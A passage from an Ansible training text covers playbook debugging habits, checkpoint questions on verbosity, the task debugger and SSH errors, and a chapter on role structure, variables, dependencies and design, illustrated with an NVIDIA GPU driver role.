When two layers disagree, the `-e` and role `vars/` layers usually win, so check them first. Extra variables passed with `-e` sit at the top of the stack, and they override almost everything else. Think of them as a note taped to the front of a binder. You read the note before you read the pages underneath it. Role `vars/` sits high too, so a value there can quietly beat the value you set in the inventory. If you find a mismatch, you have a clear starting point. Find the layer that won, decide whether that is the layer you meant to win, and then fix the one that should lose.

### 10. Prevention habits

The best debugging session is the one you never need. These habits catch most failures before a run reaches production, and each one is cheap compared with an outage at 4 PM. Think of them as the checks a pilot runs before takeoff. Nobody expects an engine to fail on a calm day, but the checklist exists because the cost of one missed item is high, and the checklist costs almost nothing.

Many of these bugs can be caught before a run starts. The habits below move the checks earlier, so a problem shows up on your laptop instead of on a production host. Each habit also has a reason behind it. Lint catches the mistakes that look harmless until a later version of Ansible reads them differently. A canary and `--check --diff` show you the change before it lands. Pinned versions mean that a fleet built today behaves the same as one built next month.

1. Run `ansible-lint` and `yamllint` in pre-commit and CI, and always run `--syntax-check`.
2. Keep playbooks small, and test one change per run on a canary.
3. Name every task, use `assert` for preconditions, and avoid cleverness in Jinja.
4. Run `--check --diff` before real runs, and add verification tasks after changes.
5. Pin the versions of ansible-core, collections and target packages.
6. Keep `command` and `shell` tasks rare and guarded, and be explicit about `changed_when` and `failed_when`.
7. Avoid `ignore_errors`, and use a targeted `failed_when` instead.
8. When you find a bug, write the failing case as a Molecule test (4.13).

Start with the first habit, because it runs before any host is touched.

### 12. Common mistakes

Debugging mistakes waste time more often than they cause outages. The usual ones are changing several things at once, and disabling a check to make an error go away. Each one hides the cause you are looking for.

Most of these mistakes feel like progress when you make them. Each one hides the real failure, or makes the next failure harder to find. Take `ignore_errors: true` as an example. The run turns green, the team goes home, and the broken step is still broken. The next person to run the playbook meets a stranger failure in a later task, one that has nothing to do with the original problem. The fix looked clean, but it moved the error somewhere harder to see.

Changing several things at once is another trap. Suppose you change the user, the key and the port in one go, and the connection works. You now have three edits and one result, and you cannot tell which edit fixed the problem. If the connection breaks again next month, you have no idea which setting to look at first. Change one thing, run the check, and record the result.

- Rerunning blindly, or adding `ignore_errors: true`, instead of understanding the failure.
- Debugging at `-vvvv` everywhere, which drowns you in output, or never going above the default level.
- Using `--start-at-task` without the facts and variables from the tasks it skipped.
- Not comparing a failing host with a healthy one.
- Disabling host key checking or sudo safeguards to "get it working".
- Leaving debug output that shows secrets in committed playbooks or CI logs.
- Debugging on production hosts instead of reproducing the problem on a disposable one.
- Treating every error as an Ansible problem, when the cause is the underlying command, package or kernel state.
- Not recording the fix as a lint rule, assertion or test.

The fix for most of these is to slow down and compare the failing host with a healthy one. Two hosts that run the same playbook and differ in one place are the clearest teacher you will get. Put them side by side, list every difference you can find, and test the differences one at a time. The first difference that breaks the failing host is usually the cause.

### 13. Interview angles

Interviewers want a method, not a lucky guess. A candidate who says "I would check the logs" has said very little. A candidate who says "I would first find which layer failed, then compare a failing host with a healthy one, then reproduce on one host" has shown how they think. Describe the layers you check, in order, and how you confirm each one before you move on.

These questions are worth practising out loud. Speaking the answer aloud shows whether you can explain the reasoning, and that is what the interviewer is listening for. Each one comes with the key points an answer should cover, so use them as a checklist after you have given your own answer.

- "A playbook works on most hosts but fails on a few. How do you debug?" Compare facts, variables, OS and network path. Run `-vvv` on one host, and reproduce the failure manually.
- "What does each verbosity level add? How do you get the SSH command and module arguments?"
- "How do you run a module by hand on the target?" Use `ANSIBLE_KEEP_REMOTE_FILES`, then `explode` and `execute`.
- "What is the task debugger and when do you use it?"
- "A deployment is slow. How do you find out why and speed it up?"
- "How do you find which layer a failure belongs to?"
- "What do you do when a playbook partially applies changes to 50 nodes and fails?" Rerun it idempotently, limit it to the failed hosts, use a canary, and plan a rescue or rollback.

### Checkpoint questions (20)

<details>
<summary>1. What are the five diagnostic layers when an Ansible playbook fails, and how do you distinguish them in seconds?</summary>

1. **Parse / Syntax Layer.** It fails before any task starts. Look for bad YAML indentation, tabs, an unquoted `{{ var }}` at the start of a line, misspelled task keywords, or missing collections. The checks are `--syntax-check`, `yamllint` and `ansible-lint`.
2. **Connection Layer (`UNREACHABLE`).** Look for an SSH timeout, a DNS failure, a wrong `ansible_user` or key, a changed host key, a `MaxStartups` rate limit, or an unmounted or full `remote_tmp`.
3. **Data / Template Layer (`FAILED` before the module runs on the target).** Look for `AnsibleUndefinedVariable`, the wrong variable precedence, a `when:` string-versus-boolean error, or unbalanced Jinja braces.
4. **Privilege / Module Layer (`FAILED` during the wrapper invocation).** Look for `Missing sudo password`, `requiretty`, a missing `/usr/bin/python3`, a missing `acl` for `become_user`, or a `MODULE FAILURE` traceback caused by a missing target Python library such as `psycopg2`.
5. **Application / Command Layer (`FAILED` with a non-zero `rc`).** The module ran. The underlying package manager, service or CLI command, such as `nvidia-smi` or `nginx -t`, rejected the state change.
</details>

<details>
<summary>2. What specific diagnostic detail does each verbosity flag (`-v`, `-vv`, `-vvv`, `-vvvv`) add (*Ansible: Up and Running*, chapter 8)?</summary>

- **`-v`** prints the **module return dictionary** (`stdout`, `stderr`, `rc`, `msg`, `changed`) for each task.
- **`-vv`** adds the **file path and line number** of every task and handler, the variable files that load, and the exact **`false_condition`** expression that caused a task to be skipped.
- **`-vvv`** adds the **SSH connection commands** (`SSH: EXEC ssh ...`), the remote temporary directory paths (`~/.ansible/tmp/.../AnsiballZ_*.py`), and the exact **invocation arguments** passed into each module.
- **`-vvvv`** passes `-vvv` to the underlying `ssh` client. It prints the full SSH key exchange, cipher, `ProxyJump` and authentication debug traces.
</details>

<details>
<summary>3. How do you make Ansible output human-readable for multi-line `stdout`/`stderr` tracebacks, and how do you log runs to a file (*Ansible: Up and Running*, chapter 8)?</summary>

Set **`stdout_callback = yaml`** in `[defaults]` in `ansible.cfg`. Newer `ansible-core` releases can use `result_format = yaml` under the `default` callback instead, and `stdout_callback = debug` also works. Multi-line `stdout` and Python tracebacks then render with real line breaks, not escaped `\n` strings. To keep a copy on disk, set **`log_path = ./ansible.log`**. Set `no_log: true` on any task that handles secrets, so the credentials are not written to `ansible.log`.
</details>

<details>
<summary>4. How do `verbosity: 1` on `ansible.builtin.debug` and `quiet: true` on `ansible.builtin.assert` keep production playbooks clean?</summary>

- **`verbosity: 1`** on a `debug` task hides its output during a normal run. The output appears only when you pass `-v` or a higher level. You can leave diagnostic probes in your playbooks permanently without cluttering routine logs.
- **`quiet: true`** on an `assert` task hides the verbose `"msg": "All assertions passed"` banner on every host. The task still fails with `fail_msg` whenever an assertion fails.
</details>

<details>
<summary>5. What fields does `ansible.builtin.stat` return, and how do you use them with `assert`?</summary>

Registering `stat: { path: /etc/nginx/conf }` into `st` fills `st.stat` with these fields:
- **`exists`** (`bool`) tells you whether the path exists at all. Always check `st.stat.exists` first.
- **File type booleans:** **`isdir`**, **`isreg`** (regular file), **`islnk`** (symlink, plus `lnk_source`), **`isblk`**, **`ischr`**, **`isfifo`** and **`issock`**.
- **Ownership and permissions:** **`uid`**, **`gid`**, **`pw_name`** (owner username), **`gr_name`** (group name), **`mode`** (octal string such as `'0755'`), and `rusr`, `wusr` and `xusr`.
- **Size, timestamps and integrity:** **`size`**, **`atime`**, **`mtime`**, **`ctime`**, and **`checksum`** (SHA-1).
</details>

<details>
<summary>6. How do you enable the interactive Ansible Task Debugger, and what are its five trigger modes (*Ansible: Up and Running*, chapter 8)?</summary>

You can enable the debugger with `strategy: debug`, with the `debugger:` keyword on a play, role, block or individual task, or with `enable_task_debugger = True` in `ansible.cfg`. You can also set the environment variable **`ANSIBLE_ENABLE_TASK_DEBUGGER=True`**. The five `debugger:` values are:
1. **`on_failed`**: drop into the debugger whenever a task fails.
2. **`on_unreachable`**: drop into the debugger when a host is `UNREACHABLE`.
3. **`on_skipped`**: drop into the debugger when a task is skipped.
4. **`always`**: pause in the debugger before and after every task.
5. **`never`**: disable the debugger for this scope, even when it is enabled globally.
</details>

<details>
<summary>7. Inside the interactive `(debug)` prompt, what is the difference between changing `task.args[key]` and changing `task_vars[key]`?</summary>

- **`p task`, `p task.args`, `p task_vars`, and `p result._result`** show the task name, the module arguments, the variables and the failure dictionary.
- **`task.args['name'] = 'chrony'`, followed by `r` (`redo`),** overwrites the module argument that is already rendered, then re-runs the task right away.
- **`task_vars['pkg'] = 'chrony'`, or `vars['pkg'] = 'chrony'`, followed by `u` (`update_task`) and `r` (`redo`),** changes the variable in context. Then `update_task` re-templates `task.args` from the original `{{ pkg }}` expression before the task runs again.
</details>

<details>
<summary>8. What is the danger of using `--start-at-task` or `--tags` while debugging a failing playbook?</summary>

Starting in the middle of a playbook, with `--start-at-task "Configure Slurm"` or `--tags slurm_conf`, skips every earlier task in the play. Suppose an earlier task used `register`, `set_fact` or `include_vars` to compute a variable that `"Configure Slurm"` needs. The task then fails with a misleading `AnsibleUndefinedVariable` error that would never appear in a full run. Make sure `gather_facts: true` runs, or fact caching is enabled, and tag the essential variable-setup tasks with `tags: [always]`.
</details>

<details>
<summary>9. How do you reproduce and debug a failing Ansible module directly on the target host (`ANSIBLE_KEEP_REMOTE_FILES=1` and `AnsiballZ`)?</summary>

1. Run the failing task with **`ANSIBLE_KEEP_REMOTE_FILES=1`** and **`-vvv`**: `ANSIBLE_KEEP_REMOTE_FILES=1 ansible gpu001 -m ansible.builtin.apt -a "name=chrony" -vvv`
2. Copy the remote path printed in the `-vvv` output, `~/.ansible/tmp/ansible-tmp-.../AnsiballZ_apt.py`, then SSH into `gpu001`.
3. Run **`python3 AnsiballZ_apt.py explode`**. It unpacks the self-contained zip bundle into `./debug_dir/`, which holds the readable Python module script and the JSON `args` file.
4. Inspect or edit `./debug_dir/`, then run **`python3 AnsiballZ_apt.py execute`**, or run it under `python3 -m pdb`, to see the exact local exception. When you finish, delete the temp directory.
</details>

<details>
<summary>10. What causes `ERROR: found unacceptable key (unhashable type)` versus `mapping values are not allowed here` when parsing a playbook?</summary>

- **`found unacceptable key (unhashable type)`** happens when an unquoted value starts with `{{ var }}`, as in `dest: {{ my_path }}/file.conf`. YAML reads the `{` at the start of the value as a flow mapping, and it treats `{{ my_path }}` as a nested dictionary key. A dictionary cannot be a key, so the parse fails. Quote the whole value, as in `dest: "{{ my_path }}/file.conf"`.
- **`mapping values are not allowed here`** happens when an unquoted string contains a colon followed by a space, as in `msg: Failed: check logs`, or when a line has wrong indentation after a key. Quote the string, as in `msg: "Failed: check logs"`.
</details>

<details>
<summary>11. Why does an SSH connection fail with `Too many authentication failures` even when the right SSH key is present, and how do you fix it?</summary>

If your local `ssh-agent` holds six or more SSH keys, as `ssh-add -l` shows, OpenSSH offers each key in the agent one at a time before it tries the `-i` identity file set for the host. The remote `sshd` has a `MaxAuthTries` limit, whose default is `6`. Once you exceed it, the server disconnects with `Too many authentication failures`. Add **`-o IdentitiesOnly=yes`** to `ssh_args` in `ansible.cfg`, or to `~/.ssh/config`. Then SSH offers only the key configured for that host.
</details>

<details>
<summary>12. In *Ansible: Up and Running*, chapter 8, why did the `git` task fail with `Permission denied (publickey)` on the remote host when SSH agent forwarding was configured, and what are the three checks?</summary>

When a remote host clones a private repository (`git@github.com:...`) through SSH agent forwarding, check three things:
1. Run `ssh-add -L` on the control node to confirm that your private key is loaded into `ssh-agent`. macOS and Linux agents can lose keys after a reboot.
2. Run `ansible web -vvv -m ping` to confirm that `-o ForwardAgent=yes` is passed to `ssh`.
3. Make sure the `git` task runs as the connected SSH user, with `become: false`, rather than with `become: true` as `root`. `sudo` clears `SSH_AUTH_SOCK` by default, unless `Defaults env_keep += "SSH_AUTH_SOCK"` is set in `/etc/sudoers`.
</details>

<details>
<summary>13. How do `key_options` and `exclusive: true` on `ansible.posix.authorized_key` secure automation SSH keys (*Ansible: Up and Running*, chapter 8)?</summary>

- **`key_options: 'no-port-forwarding,from="93.184.216.34"'`** adds OpenSSH restrictions in front of the public key in `~/.ssh/authorized_keys`. `sshd` then accepts that key only when the TCP connection comes from the control node or bastion IP, `93.184.216.34`, and it refuses port-forwarding requests.
- **`exclusive: true`** removes every other public key from `~/.ssh/authorized_keys` that the task does not manage. This revokes any leftover manual keys or keys from departed admins.
</details>

<details>
<summary>14. What causes `Failed to create temporary directory` or `Permission denied` when executing modules on a hardened Linux node?</summary>

1. The automation user's home directory is missing, full (check with `df -h` and `df -i`), or read-only.
2. `/tmp`, or the user's home filesystem, is mounted with the **`noexec`** mount option. That stops `/usr/bin/python3` or the script wrappers from running out of `remote_tmp`.

To fix it, set `remote_tmp = /var/tmp/.ansible-${USER}/tmp`, or another writable and executable path, under `[defaults]` in `ansible.cfg`.
</details>

<details>
<summary>15. Why does a command succeed when you run it interactively over SSH (`ssh gpu01 nvidia-smi`), yet fail inside an Ansible `command` or module task?</summary>

An interactive SSH login shell reads `/etc/profile`, `~/.bash_profile` and `~/.bashrc`. These files often add `/usr/local/cuda/bin` or `/opt/slurm/bin` to `PATH`, load environment modules, or set proxy and locale variables. Ansible runs modules in a non-interactive, non-login shell with a minimal default `PATH` of `/usr/bin:/bin`. Use absolute binary paths, such as `/usr/local/cuda/bin/nvcc`. Or pass the variables explicitly with **`environment: { PATH: "/usr/local/cuda/bin:{{ ansible_env.PATH }}" }`** on the task or the play.
</details>

<details>
<summary>16. How does the `type_debug` filter help diagnose mysterious `when:` or template failures?</summary>

Print **`debug: { msg: "{{ my_var | type_debug }}" }`** to see the exact Python type of `my_var` at run time. It shows whether `gpu_count` is a `str` (`"8"`) instead of an `int` (`8`), whether `enabled` is the string `"False"` instead of the boolean `False`, or whether a string is wrapped as `AnsibleUnsafeText`.
</details>

<details>
<summary>17. How do `timer`, `profile_tasks` and `profile_roles` in `ansible.cfg` pinpoint why a playbook is slow?</summary>

Set `callbacks_enabled = timer, profile_tasks, profile_roles` in `[defaults]` in `ansible.cfg`. Then the run prints the timestamp and the elapsed wall-clock seconds after every task. At the end of the run, it prints a sorted leaderboard of the top 20 slowest tasks and roles. That leaderboard shows at a glance whether the time goes to `Gathering Facts`, `apt update`, a slow `loop:`, or an SSH connection that is not multiplexed.
</details>

<details>
<summary>18. What causes `kex_exchange_identification: Connection closed by remote host` when running Ansible with `forks = 100` through a bastion host?</summary>

When 100 Ansible worker forks open SSH connections at the same moment, through one bastion or jump host, or to one target through `delegate_to`, the bastion's OpenSSH daemon can hit its **`MaxStartups`** limit. The default is `10:30:100`. Once 10 concurrent handshakes are in flight, the daemon starts randomly dropping unauthenticated connections. `fail2ban` can cause the same error. Enable `ControlPersist` multiplexing, raise `MaxStartups 100:30:200` and `MaxSessions 100` in the bastion's `/etc/ssh/sshd_config`, or cap the concurrency with `forks` or `throttle`.
</details>

<details>
<summary>19. How do you triage a playbook failure when 40 out of 500 GPU nodes fail during a fleet run?</summary>

Do not read 40 tracebacks one by one. Group the failures by their error message, and then by inventory topology.
1. Extract and count the unique failure messages: `grep -E "fatal:|FAILED" ansible.log | sed 's/.*=> //' | sort | uniq -c | sort -rn`.
2. Intersect the failing host list with your inventory groups, such as `rack_*`, `gpu_*` and the OS kernel version. For example, this shows whether all 40 nodes share one ToR switch, one rack PDU, one NFS mount or one Ubuntu kernel version.
3. Reproduce the problem on one representative failing host with `--limit <host> -vvv`.
</details>

<details>
<summary>20. What should you do before closing an incident caused by an Ansible playbook bug?</summary>

Turn the failure into an automated guardrail, so the same bug cannot reach the fleet again.
1. If a variable was missing or malformed, add an **`ansible.builtin.assert`** task in `pre_tasks`, or in `meta/argument_specs.yml`.
2. If the bug was a syntax or module anti-pattern, enable the matching **`ansible-lint`** rule in CI.
3. If the bug was a host-state or idempotency regression, add the reproduction case to the role's **Molecule and Testinfra** test suite, using `molecule converge && molecule idempotence && molecule verify`.
</details>

## 4.11 Ansible roles and collections

### 1. Anatomy of a role

A team has the same NTP setup copied into five playbooks, and each copy has drifted a little. A role packages that setup once, with its tasks, defaults and templates in one folder. Every playbook then calls the role, so a fix lands everywhere at the same time. The anatomy below is what sits inside that folder, and why each part is where it is.

You are about to write a role for the NVIDIA driver, and the first question is where each piece goes. Think of a role as a kitchen with labelled drawers. The knives go in one drawer, the recipes in another, and the spare parts in a third. A cook who walks into any kitchen of this design knows where to look, and that is the whole point of the fixed layout. A role is a directory with a fixed layout, and each subdirectory has one job. Once you know the layout, anyone who opens the role can find the part they need without asking the author. The tree below shows what a driver role looks like on disk.

```text
roles/gpu_driver/
├── defaults/main.yml          # public interface: low-precedence defaults users override
├── vars/main.yml              # internal constants (high precedence; avoid user-facing settings here)
├── vars/Debian.yml            # OS-specific internal values (loaded with include_vars/first_found)
├── tasks/main.yml             # entry point
├── tasks/install.yml          # split big roles into task files
├── tasks/configure.yml
├── tasks/validate.yml
├── handlers/main.yml
├── templates/                 # Jinja2 (*.j2)
├── files/                     # static files copied as-is
├── meta/main.yml              # galaxy metadata, dependencies, supported platforms
├── meta/argument_specs.yml    # input validation + documentation
├── library/                   # role-local modules (optional)
├── module_utils/, plugins/    # role-local plugins (optional; usually in collections)
├── README.md                  # purpose, variables, examples, tested platforms
└── molecule/default/          # tests (4.13)
```

Notice that `defaults/` and `vars/` answer different questions. One holds settings a user may change, and the other holds values the role keeps for itself. The tree also shows `tasks/` split into several files. A large role is easier to read when each phase has its own file, and a reader who wants only the validation step can open one short file rather than scrolling a long one.

Create the skeleton with `ansible-galaxy role init gpu_driver`, or with `ansible-galaxy init`. The command writes the empty folders above, so you start from the same shape every other role uses. Ansible then looks for roles in `roles_path`, in a `roles/` directory next to the playbook, and in installed collections under the name `namespace.collection.role`. The name is the address. If a playbook says `gpu_driver` and Ansible cannot find it under the paths it checks, the run fails before any task starts, and the message names the role it could not find.

The same idea works on a larger playbook. Splitting the monolithic `mezzanine.yml` playbook gives reusable `database` and `mezzanine` roles, and the refactored playbook is `mezzanine-across-hosts.yml`. Ansible also resolves relative file paths inside a role in a fixed order.

Here is where the `copy` module looks. Suppose a task in `roles/database/tasks/main.yml` says `copy: src=pg_hba.conf ...`. The task names only the file, not the folder, so Ansible has to search for it. It works like a receptionist with a list of rooms to check. The receptionist looks in the most specific room first, and only moves to the next room when the first is empty. When a task in `roles/database/tasks/main.yml` runs `copy: src=pg_hba.conf ...` or `script: setadmin.py`, Ansible checks these six locations in order, and it stops at the first match. The order matters when two folders hold a file with the same name. The role's own `files/` folder wins over the playbook's folder, which is what you want, because the role carries its own copy. The function `role_file_search_candidates()` in `code/part04/ansible_roles_collections.py` models the same search.

1. `./roles/<role_name>/files/`
2. `./roles/<role_name>/`
3. `./roles/<role_name>/tasks/files/`
4. `./roles/<role_name>/tasks/`
5. `./files/` (adjacent to the top-level playbook)
6. `./` (the top-level playbook directory)

The `template` module works in a similar way. It searches `./roles/<role_name>/templates/` first, and only then falls back to `./templates/`.

The same chapter, in Examples 9-7 and 9-8, shows how the two roles divide their variables. Look at the split as a worked case. In `roles/database/defaults/main.yml`, settings a user can override live in `defaults/`, such as `postgres_packages: [acl, libpq-dev, postgresql, python3-psycopg2]` and `locale: en_US.UTF-8`. A user of the database role may want a different locale, so the value is a default they can change. Paths built from those inputs live in `roles/mezzanine/vars/main.yml`, such as `mezzanine_venv_path: "{{ mezzanine_venv_home }}/{{ mezzanine_proj_name }}"` and `mezzanine_settings_path: "{{ mezzanine_proj_path }}/{{ mezzanine_proj_app }}"`. Nobody should type in the full path by hand, because it is built from the name and home directory. Setting it in `vars/` keeps the assembly in one place. The task phases are split across `setup.yml`, `django.yml` and `nginx.yml`, which `roles/mezzanine/tasks/main.yml` includes, so each phase can be read on its own.

#### defaults versus vars

Getting this split right early saves you from fights over precedence later. Precedence is the rule Ansible uses to pick one value when the same variable is set in several places. Think of it as a stack of transparent sheets. The sheet on top shows through, and the sheets beneath it show only where the top one is blank. `defaults/main.yml` sits at the bottom of that stack, so almost any other source can override it. That is exactly what you want for a public setting. The role says, in effect, "this is my starting value, change it if you need to." Everything a user may reasonably change belongs here, with safe defaults. `vars/main.yml` works the other way. It sits high in the stack, high enough that inventory values cannot override it, so use it sparingly, for internal constants or OS-specific mappings users should not change. A setting placed there and later needed by someone becomes a fight with precedence, because the only way to change it is to edit the role. If you are in doubt, use `defaults`. A default that is too easy to override costs you nothing, while a setting that is impossible to override costs a fork of the role.

Prefix every variable with the role name, such as `gpu_driver_branch` or `gpu_driver_blacklist_nouveau`. Variables are global to the play, so a variable called `branch` in one role and `branch` in another would be the same variable. The prefix prevents that collision, and it tells a reader where a variable came from the moment they see it. Mark the difference between public and private variables: public ones are documented and stable, and private ones use the `__role_` prefix by convention. The double underscore is a signal to other readers, "this is internal, do not set it from outside."

```yaml
# roles/gpu_driver/defaults/main.yml
gpu_driver_branch: "550"                     # nvidia driver branch
gpu_driver_package_type: "open"              # open | proprietary
gpu_driver_persistence_mode: true
gpu_driver_blacklist_nouveau: true
gpu_driver_hold_packages: true
gpu_driver_fabric_manager: "{{ ansible_local.gpu.nvswitch | default(false) }}"
gpu_driver_validate_gpu_count: 0             # 0 disables the count check
```

Each line sets a starting value that a user can override. Read the file as a menu with a recommended choice already selected. The `gpu_driver_branch` line picks the driver series, and the `gpu_driver_package_type` line picks between the open and proprietary kernel modules. The `gpu_driver_fabric_manager` line is the only one that reads a fact, which means it looks at what Ansible found on the machine. It falls back to `false` when that fact is missing, so a node without NVSwitch does not fail on a missing value. Notice the `0` on the last line, which turns off the GPU count check. A value of `0` is easier to read than an empty value, because the type stays a number, and the argument spec later in this chapter can check that it is one.

#### tasks, handlers and entry points

The task file is where the role starts running. It loads the OS-specific values first, then runs each phase in turn.

```yaml
# roles/gpu_driver/tasks/main.yml
- name: Include OS-specific variables
  ansible.builtin.include_vars: "{{ lookup('ansible.builtin.first_found', params) }}"
  vars:
    params:
      files:
        - "{{ ansible_facts['distribution'] }}-{{ ansible_facts['distribution_major_version'] }}.yml"
        - "{{ ansible_facts['os_family'] }}.yml"
        - default.yml
      paths: ["{{ role_path }}/vars"]

- name: Prerequisites
  ansible.builtin.import_tasks: prerequisites.yml
  tags: [gpu_driver_prereq]

- name: Install driver
  ansible.builtin.import_tasks: install.yml
  tags: [gpu_driver_install]

- name: Configure
  ansible.builtin.import_tasks: configure.yml
  tags: [gpu_driver_config]

- name: Validate
  ansible.builtin.import_tasks: validate.yml
  when: gpu_driver_validate_gpu_count | int > 0
  tags: [gpu_driver_validate]
```

```yaml
# roles/gpu_driver/handlers/main.yml
- name: gpu_driver | reload nvidia persistence daemon
  ansible.builtin.systemd_service:
    name: nvidia-persistenced
    state: restarted
    daemon_reload: true
```

Read the entry point from top to bottom, the way Ansible runs it. The first task loads the OS-specific values, so every later task can use names like `gpu_driver_pkgs` without caring whether the node runs Ubuntu or Rocky. Then the prerequisite, install and configure phases run in that order. Each `import_tasks` line pulls in a file and gives it a tag, so an operator can run only the configuration step with `--tags gpu_driver_config` while the install step stays untouched.

The handler at the bottom does its work only when something notifies it. A task that changes the persistence settings can say `notify: gpu_driver | reload nvidia persistence daemon`, and Ansible then restarts the service once at the end of the play, not once for every change. That is why handlers exist. A handler is a task that waits.

The validate step runs only when a caller sets `gpu_driver_validate_gpu_count` above zero. Handler names are global in a play too, so give each one a namespace such as `role | action`. That keeps two roles from triggering each other's handlers. If two roles both named a handler `restart daemon`, a notify from one could restart the other role's service without anyone meaning it to.

#### meta and dependencies

```yaml
# roles/gpu_driver/meta/main.yml
galaxy_info:
  author: Platform team
  description: Install and configure NVIDIA data-centre drivers
  license: Apache-2.0
  min_ansible_version: "2.16"
  platforms:
    - { name: Ubuntu, versions: [jammy, noble] }
    - { name: EL, versions: ["8", "9"] }
  galaxy_tags: [nvidia, gpu, driver]
dependencies:
  - role: common_base                # runs before this role; keep dependency lists short
```

The `galaxy_info` block is the label on the box. It tells Galaxy and any reader who wrote the role, what it does, what license covers it, and which operating systems it was tested on. The `platforms` list is a promise to the caller. A role that lists Ubuntu and EL 8 and 9 is claiming those systems. A caller on a different system should not expect it to work.

A dependency runs before the role that lists it. Imagine a `common_base` role that sets up time sync and SSH hardening. The `gpu_driver` role lists it under `dependencies:`, so a caller gets the base setup first, without remembering to call it. It runs once per play, unless `allow_duplicates: true` is set or its parameters differ. Deep chains of dependencies are hard to read and hard to test. A reader who wants to know why a task ran has to follow the chain up through several `meta/main.yml` files. Keep the list short, and use dependencies only for true prerequisites. Put the rest of the order in the playbook, where operators can see it in one place.

### 2. Using roles

A playbook that calls a role should read like a table of contents. The reader sees which roles run on which hosts, and the details live inside the roles. This section shows what the call looks like and what it passes in, so the playbook stays short even when the work behind it is large.

Suppose the driver must run on every GPU node, but only after a drain step on some of them. A `roles:` list alone cannot express that. Ansible offers three ways to call a role, and each suits a different case.

```yaml
# Classic: roles run before tasks in the play
- hosts: gpu
  become: true
  roles:
    - common_base
    - role: gpu_driver
      vars: { gpu_driver_branch: "550", gpu_driver_validate_gpu_count: 8 }
      tags: [driver]
    - { role: dcgm, when: "'gpu' in group_names" }

# Static import (fixed at parse time)
- hosts: gpu
  tasks:
    - ansible.builtin.import_role: { name: gpu_driver }

# Dynamic include (runtime decisions, loops, other entry point)
- hosts: gpu
  tasks:
    - name: Run only the validation entry point
      ansible.builtin.include_role:
        name: gpu_driver
        tasks_from: validate
      vars: { gpu_driver_validate_gpu_count: 8 }

    - name: Apply a role once per item
      ansible.builtin.include_role: { name: mount_fs, apply: { tags: [mounts] } }
      loop: "{{ filesystems }}"
      loop_control: { loop_var: fs }
```

The `roles:` list runs before the play's tasks. `import_role` is fixed at parse time, while `include_role` decides at runtime. It can call `tasks_from` and run once for each item in a list.

Parse time means the moment Ansible reads the playbook and builds its full plan, before any host is touched. A static import is like a printed itinerary. Every stop is written down before the trip starts, and `--list-tasks` can show you all of them. A dynamic include is more like a taxi driver who asks at each corner where to go next. It can decide based on a value that only exists during the run, such as a fact or the result of an earlier task. The price of that flexibility is that you cannot see the full list ahead of time.

Run order is `pre_tasks`, then role dependencies and roles, then `tasks`, then `post_tasks`. Handlers flush between sections, and a play can mix roles and tasks. Because `import_role` and `include_role` sit inside the task flow, they can run a role after a reboot or a drain step, which `roles:` cannot do. A GPU node that must be drained before its driver changes needs exactly that. The drain task runs first, and then the driver role runs in the same play. Use `roles:` for simple cases, and the other two for mid-task roles.

### 3. Designing good roles

A good role does one job and exposes a few clear inputs. A poor role grows into a grab bag that nobody wants to change, because every change might break some caller. The rules below keep a role small enough to test and safe to reuse across teams.

Good roles follow a handful of habits, and each one guards against a particular kind of trouble. Think of these habits as the house rules of a shared workshop. Each rule exists because someone once left a tool in the wrong place, or cut a board to the wrong length, and the next person paid for it. A role that breaks a rule is not necessarily broken today, but it becomes harder to trust every time someone else depends on it. As you write a role, check it against these twelve points.

1. Give each role a single responsibility. One role should install and configure one thing, such as `gpu_driver`, `container_toolkit`, `chrony`, `slurm_client` or `dcgm_exporter`. A role named `everything` is a playbook in disguise.
2. Describe the desired state through variables, and make the tasks idempotent, so you can run the role twice and see nothing change (4.6).
3. Consider the inventory. The role should not assume that `groups['gpu']` exists, so pass the data it needs as variables, or document the requirement and assert it.
4. Keep the role portable by default. Use `ansible_facts['os_family']` mappings for package names and paths, and fail with a clear `assert` on an unsupported platform rather than half-working.
5. Validate inputs with argument specs and early `assert`s. Validate outputs with a `validate` task file that checks real behaviour, such as the `nvidia-smi -L` count, whether the service is active, and whether a port is open.
6. Keep the role safe by default. A destructive step should need an explicit variable, such as `gpu_driver_allow_downgrade: false`. A reboot should happen only when `role_allow_reboot: true` is set. When one is needed, return the fact `gpu_driver_reboot_required`, so the playbook can act on it.
7. Keep the role friendly to check mode. Use `check_mode: false` for read-only probes, so `--check` does not fail because of changes that were never made.
8. Split large roles into small task files, such as `install`, `configure`, `service` and `validate`, and select them by tags or `tasks_from`.
9. Document variables, tags, supported platforms and examples in `README.md`. Keep a `CHANGELOG.md`, and use semantic versions.
10. Test the role with Molecule scenarios and linters, which you will meet in 4.13.
11. Never hide secrets in a role. Accept them as variables from Vault or another secret store, and use `no_log` inside the role.
12. Avoid role-level `vars/` for knobs, and avoid `set_fact` that leaks global names. Prefer `__role_private` names for anything internal.

### 9. Common mistakes

Role mistakes spread. One bad default lands in every playbook that uses the role, so a small error costs more here than it would in a single playbook. Read this list with the callers of your roles in mind.

Most trouble with roles comes from a few habits, and you may recognise some of them in your own repositories. Each mistake below looks reasonable on the day it is made. A role that does "a little of everything" is convenient at first, and it becomes a burden when a second team needs one piece and cannot take the rest. Read the list as a set of early warnings, and check your own roles against it when a change feels easy.

Watch for roles that are really whole playbooks. The opposite mistake is splitting roles so finely that every playbook needs twenty of them.

Unprefixed variables collide across roles, and interface variables in `vars/` cannot be overridden. Hidden reliance on inventory groups breaks a role wherever the groups are named differently.

Deep dependency chains and `allow_duplicates` tricks hide the execution order.

A role without input validation fails with obscure errors when a caller makes a typo.

Hard-coded package names and paths work for one distribution only, and a role without platform assertions gives no warning.

Unpinned Galaxy dependencies can change underneath you, and unreviewed third-party roles run as root.

Non-idempotent roles cause trouble, and so do handlers with unnamespaced names that clobber each other.

Secrets embedded in role files are a mistake, and so are roles that reboot machines unexpectedly.

A role with no README, tests or changelog is hard to trust, and breaking interface changes need a major version bump.

Mixing environment data such as inventories into shared roles and collections makes them harder to reuse. A role that carries one lab's IP addresses cannot be handed to a second lab without edits, and every edit is a new fork to maintain. Check new roles against this list.

### 10. Interview angles

Role and collection questions probe whether you can share work without sharing risk. Explain versioning, ownership and the way a fix reaches each consumer. A strong answer names a concrete situation, such as a driver fix that must reach three clusters, and then walks through the path the fix takes. A weak answer lists features without saying why any of them matter.

- "What is a role? Structure? `defaults` vs `vars`?"
- "How do you design a role interface? How do you validate arguments?" (prefixed defaults, argument specs, asserts.)
- "Role vs collection; when do you build a collection?"
- "How do you manage third-party dependencies safely?" (pin, mirror, review, test upgrades.)
- "`import_role` vs `include_role` vs `roles:`?"
- "How would you make a role portable across Ubuntu and RHEL?"
